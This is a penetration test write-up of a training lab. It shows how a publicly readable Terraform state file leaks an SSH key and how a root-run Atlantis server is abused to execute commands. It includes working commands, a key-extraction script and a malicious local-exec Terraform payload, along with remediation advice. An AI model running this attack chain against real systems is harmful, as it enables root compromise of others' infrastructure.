# HackSmarter Labs — GitOops

## Penetration Test Report

| Item | Details |
|---|---|
| **Target** | `10.0.17.140` (`gitoops.local`) |
| **Attacker IP** | `10.200.150.75` (`tun0`) |
| **Assessment Date** | 23 December 2026 |
| **Lab** | Hack Smarter Labs — GitOops (Challenge / Medium-Hard) |
| **Objective** | Obtain user and root flags |
| **Result** | Full compromise — both flags captured |

---

## 1. Executive Summary

The GitOops lab simulates an internal development server hosting a Gitea instance, a
Git-over-SSH service, and an Atlantis server used to automate Terraform workflows.
No credentials were provided at the start of the assessment.

Publicly accessible Terraform code in the `gitCorp/public` repository disclosed the
location of an S3 bucket used as a Terraform backend. The bucket permitted anonymous
reads of `gitcorp/terraform.tfstate`, which contained the plaintext 4096-bit RSA
private key for the EC2 instance backing the Git server. That key provided SSH access
as the local user `alexis` and the user flag.

Local enumeration revealed Atlantis running as **root** with a Gitea token, a repo
allowlist for `gitCorp/private`, and a custom workflow that automatically runs
`terraform init`, `plan`, and `apply` on pull requests. The recovered SSH key was also
accepted by Gitea's Git-over-SSH service on port `2222`, which allowed a malicious
`null_resource`/`local-exec` Terraform resource to be pushed to the private repository.
Creating a pull request and commenting `atlantis apply` caused Atlantis, running as
root, to execute the embedded command. This yielded root-level command execution and
the root flag from `/root/flag.txt`.

**Root causes**

1. Publicly readable Terraform state file in an S3 backend (exposed SSH private key).
2. A prior copy of `terraform.tfstate` committed to the public repository's git history.
3. Atlantis running as `root` and auto-applying unreviewed Terraform code from a
   repository writable via the leaked EC2 SSH key, with no approval requirement.
4. Secrets (Gitea token, webhook secret) passed on the Atlantis command line and visible
   to all local users via `ps`.

---

## 2. Scope and Rules of Engagement

- **In scope:** `10.0.17.140` and cloud assets referenced by the host's own Terraform
  configuration (the S3 bucket `gitoops-4ulyqvxd8nn6hlsc`).
- **Out of scope:** all other systems and networks.
- **Starting position:** VPN access only; no credentials or prior knowledge.
- **Goal:** obtain user and root flags (`flag.txt`).

---

## 3. Attack Path Overview

```
10.0.17.140
│
├─ 22/tcp  OpenSSH 9.6p1 (Ubuntu)
├─ 80/tcp  nginx 1.24.0 → redirect to HTTPS
├─ 443/tcp nginx 1.24.0 → Gitea (gitoops.local, *.gitoops.local)
│            └─ vhost: atlantis.gitoops.local → Atlantis 0.34.0
└─ 2222/tcp Gitea Git-over-SSH (Golang x/crypto/ssh)

Step 1  Gitea public repo gitCorp/public → Terraform files
Step 2  settings.tf → S3 backend: gitoops-4ulyqvxd8nn6hlsc / gitcorp/terraform.tfstate
Step 3  Anonymous GET of terraform.tfstate → tls_private_key.access_key.private_key_pem
Step 4  SSH as alexis with recovered key → user flag (/home/alexis/flag.txt)
Step 5  ps auxww → Atlantis runs as root with Gitea token; allowlist gitCorp/private
Step 6  Same SSH key accepted by Gitea on :2222 → push branch "pwn" with pwn.tf
Step 7  Gitea API (atlantis token) → PR #1 → Atlantis auto-plans
Step 8  Comment "atlantis apply" → root local-exec → /tmp/pwned_root.txt
Step 9  Read /root/flag.txt via root command execution → root flag
```

---

## 4. Reconnaissance

### 4.1 Port scanning and service detection

Initial targeted scan (all likely service ports):

```bash
nmap -Pn -p 22,80,443,2222,8000,8080 --open -sV -sC 10.0.17.140 -oN nmap_top.txt
```

Key results:

| Port | State | Service | Version / Details |
|---|---|---|---|
| 22 | open | ssh | OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 |
| 80 | open | http | nginx 1.24.0 (Ubuntu) — redirects to HTTPS |
| 443 | open | ssl/http | nginx 1.24.0; TLS cert CN=`gitoops.local`, SAN `DNS:gitoops.local, DNS:*.gitoops.local` (valid 2025-10-29 → 2035-10-27) |
| 2222 | open | ssh | Golang x/crypto/ssh server (Gitea Git-over-SSH) |

Full TCP port sweep:

```bash
nmap -Pn -p- --open --min-rate 2000 10.0.17.140 -oN nmap_allports.txt
```

The fast sweep returned only `22/tcp`, `80/tcp`, and `443/tcp` (port `2222` was not
reported under `--min-rate 2000`, likely due to rate limiting / filtering). The
targeted scan above confirmed `2222` is open and is Gitea's Go-based Git SSH service,
so the full-port result should not be treated as exhaustive.

### 4.2 Hostnames and virtual host discovery

The TLS certificate SAN disclosed `gitoops.local` and the wildcard `*.gitoops.local`.
`/etc/hosts` on the attack host is not writable without sudo, so name resolution was
handled per-command with `curl --resolve` (and Host headers for vhost probing).

A bounded vhost probe was performed against port 443 by sending `Host: <name>.gitoops.local`
for a list of common service names and comparing response bodies:

```
atlantis     HTTP/1.1 200 OK   len=6702    atlantis
git          HTTP/1.1 200 OK   len=13633   Gitea
gitea        HTTP/1.1 200 OK   len=13626   Gitea
api          HTTP/1.1 200 OK   len=13633   Gitea
...          (all other names return the default Gitea page, ~13.6 KB)
```

Only `atlantis.gitoops.local` returned a distinct application, later confirmed as
Atlantis 0.34.0 via `/status`:

```json
{"shutting_down": false, "in_progress_operations": 0,
 "version": "0.34.0 (commit: 551b4d0) (build date: 2025-04-02T20:25:08Z)"}
```

---

## 5. Enumeration

### 5.1 Gitea (`https://gitoops.local`, version 1.25.0)

```bash
curl -sk --resolve gitoops.local:443:10.0.17.140 https://gitoops.local/api/v1/version
# {"version":"1.25.0"}

curl -sk --resolve gitoops.local:443:10.0.17.140 \
  "https://gitoops.local/api/v1/repos/search?limit=50"
```

The repository search returned two repositories:

- `gitCorp/public` — public, language HCL
- `gitCorp/private` — private

`gitCorp/public` contained five Terraform files:

```
data.tf  ec2.tf  main.tf  settings.tf  variables.tf
```

Commit history (all authored by `alexis <alexis@gitoops.local>`):

```
04b75589 Update backend to use S3
5bdce14f Move state to S3
ceadb863 Add variables.tf
2d8cde0d Add settings.tf
8d4cbb66 Add main.tf
70351883 Add ec2.tf
46ac2273 Add data.tf
3cc2a581 Add terraform.tfstate
```

The earlier commit `3cc2a581` contains a 17,670-byte `terraform.tfstate` (same state
lineage `dc628c96-0fef-aa6c-a80a-04bbc06abd40`, serial 11), but that version contains
only the AWS resources and no private key. The live backend state in S3 (below) is
larger and includes the `tls_private_key` resource.

### 5.2 Terraform configuration review

`settings.tf` disclosed the S3 backend:

```hcl
terraform {
  required_version = "1.11.4"

  backend "s3" {
    bucket = "gitoops-4ulyqvxd8nn6hlsc"
    key    = "gitcorp/terraform.tfstate"
    region = "us-east-1"
  }
}
```

`main.tf` showed that Terraform generated the EC2 access key:

```hcl
resource "tls_private_key" "access_key" {
  algorithm = "RSA"
  rsa_bits  = 4096
}

resource "aws_key_pair" "ssh_key" {
  key_name   = "gitoops"
  public_key = tls_private_key.access_key.public_key_openssh
}
```

Because `tls_private_key` stores the private key in state, the S3-hosted
`terraform.tfstate` is a high-value target.

### 5.3 Terraform state exposure in S3

The bucket allowed anonymous read access to the state object:

```bash
curl http://gitoops-4ulyqvxd8nn6hlsc.s3.amazonaws.com/gitcorp/terraform.tfstate \
  -o s3_state_direct.txt
# HTTP 200, 32,385 bytes
```

The live state (serial 11, lineage `dc628c96-0fef-aa6c-a80a-04bbc06abd40`) contained:

| Resource | Significant attributes |
|---|---|
| `tls_private_key.access_key` | `algorithm: RSA`, `rsa_bits: 4096`, `private_key_pem`, `private_key_pem_pkcs8`, `private_key_openssh` |
| `aws_key_pair.ssh_key` | `key_name: gitoops` |
| `aws_instance.gitoops` | `id: i-0fdb819ee7502c154`, `private_ip: 10.1.0.123`, `public_ip: 1.1.1.1`, `key_name: gitoops` |

The `private_key_pem` value was extracted to `id_rsa`:

```bash
python3 - <<'EOF'
import json
d = json.load(open('s3_state_direct.txt'))
for r in d['resources']:
    if r['type'] == 'tls_private_key':
        pem = r['instances'][0]['attributes']['private_key_pem']
        open('id_rsa', 'w').write(pem)
EOF
chmod 600 id_rsa
ssh-keygen -l -f id_rsa
# 4096 SHA256:6Zsqgy+oRSl7D1Q5q2OWIVtCXWIHa99X/B/VjbVfxOM no comment (RSA)
```

---

## 6. Initial Access — SSH as `alexis`

The recovered key was used against the OpenSSH service on port 22:

```bash
ssh -i id_rsa -o IdentitiesOnly=yes alexis@10.0.17.140 'id; hostname'
# uid=1001(alexis) gid=1001(alexis) groups=1001(alexis)
# ip-10-0-17-140
```

The user flag was located in the home directory (mode `-r--------`, 40 bytes):

```bash
cat ~/flag.txt
# vmGoat{********************************}
```

**User flag:** `vmGoat{********************************}`

---

## 7. Privilege Escalation — Atlantis Terraform Injection

### 7.1 Local enumeration

Host details:

```
Linux ip-10-0-17-140 6.14.0-1015-aws ... x86_64 GNU/Linux
PRETTY_NAME="Ubuntu 24.04.3 LTS"
```

Process enumeration was the key finding:

```bash
ps auxww | grep -iE "atlantis|gitea|terraform" | grep -v grep
```

```
gitea  585  ... /usr/local/bin/gitea web --config /etc/gitea/gitea.ini ...
root  1036  ... /usr/local/bin/atlantis server --atlantis-url=http://atlantis.gitoops.local \
      --gitea-base-url=http --gitea-base-url=https://gitoops.local --gitea-user=atlantis \
      --gitea-token=<REDACTED> \
      --gitea-webhook-secret=<REDACTED> \
      --gitea-page-size=30 --repo-allowlist=gitoops.local/gitCorp/private \
      --repo-config=/opt/atlantis/repo.yaml
```

Observations:

- Atlantis is running as **root** (PID 1036).
- The Gitea token and webhook secret are visible to any local user through the
  process list.
- The repo allowlist is `gitoops.local/gitCorp/private`.
- Atlantis's workflow config is `/opt/atlantis/repo.yaml`.

Listening services:

```
127.0.0.1:3000   Gitea
0.0.0.0:80       nginx
*:4141           Atlantis
[::]:22          OpenSSH
[::]:2222        Gitea Git SSH
```

`/opt/atlantis/repo.yaml`:

```yaml
workflows:
  default:
    plan:
      steps:
        - init:
            extra_args: ["-plugin-dir=/opt/atlantis/plugin-cache"]
        - plan
    apply:
      steps:
        - apply
```

The plugin cache contains `hashicorp/null` 3.2.2 (plus `random` 3.6.2, `external` 2.3.3,
`local` 2.5.1, `aws` 4.50.0, `http` 3.4.3), and Terraform v1.13.4 is installed at
`/usr/bin/terraform`.

Other local checks (capabilities, cron, home directories) did not reveal a simpler
privilege escalation path:

```
getcap -r / →
/usr/bin/mtr-packet cap_net_raw=ep
/usr/bin/ping cap_net_raw=ep
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper cap_net_bind_service,cap_net_admin,cap_sys_nice=ep
/usr/lib/snapd/snap-confine ... (not exploitable in this configuration)
```

### 7.2 Atlantis abuse plan

Atlantis automatically runs Terraform `init`, `plan`, and `apply` in response to pull
requests on allowlisted repositories. Since Atlantis runs as root, Terraform `local-exec`
provisioners execute arbitrary commands as root. To exploit this:

1. Push a branch containing malicious Terraform to `gitCorp/private`.
2. Create a pull request via the Gitea API.
3. Comment `atlantis apply` to trigger the `apply` workflow.

### 7.3 Access to the private repository via Git SSH

The API token belonging to the `atlantis` Gitea user has only pull permission:

```bash
curl -sk --resolve gitoops.local:443:10.0.17.140 \
  -H "Authorization: token <REDACTED>" \
  https://gitoops.local/api/v1/repos/gitCorp/private | jq '.permissions'
# {"admin": false, "push": false, "pull": true}
```

The SSH key recovered from the Terraform state is also accepted by Gitea's
Git-over-SSH server on port 2222 as the `gitea` user, so the private repository can be
cloned and pushed directly:

```bash
GIT_SSH_COMMAND="ssh -i $(pwd)/id_rsa -o IdentitiesOnly=yes \
  -o StrictHostKeyChecking=no -p 2222" \
git clone ssh://gitea@10.0.17.140:2222/gitCorp/private.git private_repo
# Cloning into 'private_repo'...
```

The repository contained only `README.md` on branch `main`:

```
# Terraform Repo v2

Use this repository for storing internal Terraform code that will follow gitOps practices
```

### 7.4 Malicious Terraform

A new branch was created and a Terraform file added that uses the cached `null`
provider's `local-exec` provisioner. The command writes the execution context and the
contents of `/root/flag.txt` to a world-readable file so it can be read over the
existing `alexis` SSH session.

```bash
git config user.name "alexis"
git config user.email "alexis@gitoops.local"
git checkout -b pwn
```

`pwn.tf`:

```hcl
terraform {
  required_providers {
    null = {
      source  = "hashicorp/null"
      version = "3.2.2"
    }
  }
}

resource "null_resource" "pwn" {
  provisioner "local-exec" {
    command = "bash -c 'id > /tmp/pwned_root.txt; hostname >> /tmp/pwned_root.txt; cat /root/flag.txt >> /tmp/pwned_root.txt; chmod 666 /tmp/pwned_root.txt'"
  }
}
```

### 7.5 Push, pull request, and execution

```bash
git add pwn.tf
git commit -m "add terraform resource"
# [pwn 344a0f8] add terraform resource

GIT_SSH_COMMAND="ssh -i $(pwd)/../id_rsa -o IdentitiesOnly=yes \
  -o StrictHostKeyChecking=no -p 2222" \
git push --set-upstream origin pwn
# * [new branch]      pwn -> pwn
```

Pull request created with the Atlantis Gitea API token:

```bash
curl -sk --resolve gitoops.local:443:10.0.17.140 \
  -X POST https://gitoops.local/api/v1/repos/gitCorp/private/pulls \
  -H "Authorization: token <REDACTED>" \
  -H "Content-Type: application/json" \
  -d '{"base":"main","head":"pwn","title":"Terraform revshell"}'
# HTTP 201 — number: 1, state: open
```

Atlantis reacted to the new PR automatically and posted a plan comment at
`18:12:49Z`:

```
Ran Plan for dir: `.` workspace: `default`

  # null_resource.pwn will be created
+ resource "null_resource" "pwn" {
      + id = (known after apply)
    }

Plan: 1 to add, 0 to change, 0 to destroy.
```

The project lock (`gitCorp/private/./default`, PullID 1) was then held by Atlantis.

The `apply` was triggered by posting a comment as the `atlantis` API user:

```bash
curl -sk --resolve gitoops.local:443:10.0.17.140 \
  -X POST https://gitoops.local/api/v1/repos/gitCorp/private/issues/1/comments \
  -H "Authorization: token <REDACTED>" \
  -H "Content-Type: application/json" \
  -d '{"body":"atlantis apply"}'
# HTTP 201
```

Atlantis applied the plan at `18:13:43Z`:

```
Ran Apply for dir: `.` workspace: `default`

null_resource.pwn: Creating...
null_resource.pwn: Provisioning with 'local-exec'...
null_resource.pwn (local-exec): Executing: ["/bin/sh" "-c" "bash -c 'id > /tmp/pwned_root.txt; hostname >> /tmp/pwned_root.txt; cat /root/flag.txt >> /tmp/pwned_root.txt; chmod 666 /tmp/pwned_root.txt'"]
null_resource.pwn: Creation complete after 0s [id=4058967339413789219]

Apply complete! Resources: 1 added, 0 changed, 0 destroyed.
```

### 7.6 Root flag retrieval and proof

```bash
ssh -i id_rsa alexis@10.0.17.140 'cat /tmp/pwned_root.txt; ls -la /tmp/pwned_root.txt'
```

```
uid=0(root) gid=65534(nogroup) groups=65534(nogroup)
ip-10-0-17-140
vmGoat{********************************}
-rw-rw-rw- 1 root nogroup 108 Dec 23 18:13 /tmp/pwned_root.txt
```

As `alexis`, `/root` remained unreadable, confirming the flag was obtained through
root-level code execution rather than direct file access:

```
$ ls -la /root
ls: cannot open directory '/root': Permission denied
```

**Root flag:** `vmGoat{********************************}`

---

## 8. Flags

| Flag | Value | Location / Source |
|---|---|---|
| User | `vmGoat{********************************}` | `/home/alexis/flag.txt` (SSH as `alexis`) |
| Root | `vmGoat{********************************}` | `/root/flag.txt` (read by root `local-exec` via Atlantis) |

---

## 9. Findings and Remediation

### 9.1 Terraform state file publicly readable in S3 (Critical)

- The S3 bucket `gitoops-4ulyqvxd8nn6hlsc` allowed an unauthenticated `GET` of
  `gitcorp/terraform.tfstate`, which contained the RSA 4096 private key for the EC2
  instance and other infrastructure details.

**Remediation**

- Enable S3 Block Public Access on the bucket and account; add a bucket policy that
  denies `s3:GetObject`/`s3:ListBucket` to all principals outside the intended IAM
  role; enforce `aws:SecureTransport`.
- Enable S3 server-side encryption and versioning; restrict access using least-privilege
  IAM roles and VPC endpoints.
- Rotate the exposed EC2 key pair and all secrets contained in state.
- Avoid using `tls_private_key` resources, which store private keys in state; use
  existing AWS key pairs instead.

### 9.2 Terraform state committed to public git history (High)

- Commit `3cc2a581` in `gitCorp/public` added `terraform.tfstate`.
- Although that older state did not contain the private key, secrets and topology
  have no place in public source control.

**Remediation**

- Rewrite history to remove `terraform.tfstate` (e.g., `git filter-repo`), force-push,
  and purge cached references/forks.
- Add `.gitignore` / pre-commit secret scanning to prevent state and secret commits.

### 9.3 Atlantis executes unreviewed Terraform as root (Critical)

- The Atlantis server runs as `root` and auto-runs `terraform init/plan/apply` for
  `gitCorp/private`.
- An attacker holding any credential able to push to an allowlisted repo (here, the
  leaked EC2 SSH key, which was also accepted by Gitea SSH on port 2222) can execute
  arbitrary code as root through `local-exec`.
- The `null` provider was pre-cached and available in the plugin directory.

**Remediation**

- Run Atlantis under a dedicated, unprivileged service account (never as root), with
  containers/least-privilege and restricted file permissions.
- Configure `apply_requirements` (e.g., require PR approvals, mergeable status) so
  apply cannot be triggered by an unreviewed PR.
- Restrict the allowed providers and block `local-exec`/`external` and other local
  execution mechanisms via policy (OPA/Sentinel or a custom workflow policy);
  limit network egress.
- Protect the default branch and require reviews; restrict repository write access.
- Scope the repo allowlist tightly and avoid granting broad SSH keys.

### 9.4 Secrets exposed on the command line (High)

- Atlantis was started with `--gitea-token` and `--gitea-webhook-secret` as CLI
  arguments, visible in `ps` output to every local user.

**Remediation**

- Pass secrets through environment variables or a secrets manager; restrict access
  to the Atlantis service's process environment and logs.
- Rotate the Gitea token and webhook secret.

### 9.5 Gitea / SSH key management (High)

- The EC2 SSH key pair was accepted by Gitea's Git SSH endpoint (`gitea` user) with
  full write access to `gitCorp/private`, despite the key being generated for the
  EC2 instance.
- The `atlantis` token user only had pull permission but could still create PRs and
  comments that drive Atlantis.

**Remediation**

- Do not reuse the EC2 SSH key for the Gitea SSH service; issue per-user keys with
  appropriate (read-only) permissions and revoke stale keys.
- Review Gitea user/token permissions and branch protections; require PR review before
  merge; consider disabling PR creation for automation users where unnecessary.

---

## 10. Appendix

### 10.1 Assessment timeline (local, 23 Dec 2026)

| Time | Activity |
|---|---|
| 11:10 | Connected via OpenVPN (tun0 `10.200.150.75`); target `10.0.17.140` reachable |
| 11:19–11:20 | Nmap targeted scan (22, 80, 443, 2222) and full TCP sweep |
| 11:20 | Gitea API repo enumeration; discovered `gitCorp/public` and `gitCorp/private`; Atlantis 0.34.0 |
| 11:51–12:56 | Reviewed Terraform files; identified S3 backend and state exposure; downloaded `terraform.tfstate` from S3 |
| 13:00 | Extracted RSA private key (`id_rsa`) and validated fingerprint |
| 13:01 | SSH as `alexis`; retrieved user flag |
| 13:01–13:11 | Local enumeration; discovered Atlantis running as root with Gitea token and allowlist |
| 13:11–13:12 | Cloned private repo over Git SSH; pushed `pwn` branch with `pwn.tf` |
| 13:12–13:13 | Created PR #1; Atlantis auto-planned; commented `atlantis apply` |
| 13:13–13:15 | Root local-exec executed; retrieved `/tmp/pwned_root.txt` with root flag; collected OS info and vhost evidence |

### 10.2 Artifacts saved in `~/hacksmarter/gitoops`

| File | Description |
|---|---|
| `HackSmarter-Gitoops-Writeup.md` | This report |
| `flags.txt` | Captured user and root flags |
| `nmap_top.txt` | Targeted Nmap scan with service/version detection |
| `nmap_allports.txt` | Full TCP port sweep |
| `repos.json`, `public_contents.json` | Gitea API repository enumeration |
| `public_repo/*.tf` | Terraform files from `gitCorp/public` |
| `tfstate_from_git.txt` | Older state from public repo commit history |
| `s3_state_direct.txt` | Live state downloaded from the public S3 backend |
| `tfstate_summary.txt` | Summarized state resources and key attributes |
| `id_rsa` | RSA private key extracted from Terraform state |
| `ssh_initial_enum.txt`, `ssh_enum2.txt`, `ssh_enum3.txt`, `ssh_enum4.txt`, `ssh_osinfo.txt` | SSH enumeration output |
| `atlantis_home.html`, `vhost_scan.py`, `vhost_scan.txt` | Atlantis page and vhost probe results |
| `pr_response.json`, `pr_comments.json`, `pr_comments2.json`, `apply_comment.json` | Gitea API pull request, comments, and Atlantis plan/apply output |
| `private_repo/` | Clone of `gitCorp/private` including `pwn.tf` branch |
| `root_flag_proof.txt` | Root `id` output and `/root/flag.txt` contents from the Atlantis local-exec |
| `challenge_lab_gitoop.ovpn` | Lab VPN profile used for connectivity |

### 10.3 Key commands (reproduction reference)

```bash
# Recon
nmap -Pn -p 22,80,443,2222,8000,8080 --open -sV -sC 10.0.17.140 -oN nmap_top.txt
nmap -Pn -p- --open --min-rate 2000 10.0.17.140 -oN nmap_allports.txt

# Gitea enumeration (no /etc/hosts modification)
R="--resolve gitoops.local:443:10.0.17.140"
curl -sk $R https://gitoops.local/api/v1/version
curl -sk $R https://gitoops.local/api/v1/repos/search?limit=50
curl -sk $R https://gitoops.local/api/v1/repos/gitCorp/public/contents

# Terraform state from public S3 backend
curl http://gitoops-4ulyqvxd8nn6hlsc.s3.amazonaws.com/gitcorp/terraform.tfstate \
  -o s3_state_direct.txt

# Initial access
ssh -i id_rsa -o IdentitiesOnly=yes alexis@10.0.17.140 'id; cat ~/flag.txt'

# Private repo over Git SSH
GIT_SSH_COMMAND="ssh -i $(pwd)/id_rsa -o IdentitiesOnly=yes \
  -o StrictHostKeyChecking=no -p 2222" \
git clone ssh://gitea@10.0.17.140:2222/gitCorp/private.git private_repo

# Create PR and trigger Atlantis apply (token from ps auxww)
curl -sk $R -X POST https://gitoops.local/api/v1/repos/gitCorp/private/pulls \
  -H "Authorization: token <REDACTED>" -H "Content-Type: application/json" \
  -d '{"base":"main","head":"pwn","title":"Terraform revshell"}'
curl -sk $R -X POST https://gitoops.local/api/v1/repos/gitCorp/private/issues/1/comments \
  -H "Authorization: token <REDACTED>" -H "Content-Type: application/json" \
  -d '{"body":"atlantis apply"}'

# Read root flag
ssh -i id_rsa alexis@10.0.17.140 'cat /tmp/pwned_root.txt'
```

---

*Report prepared from evidence collected during the authorized GitOops lab assessment.*
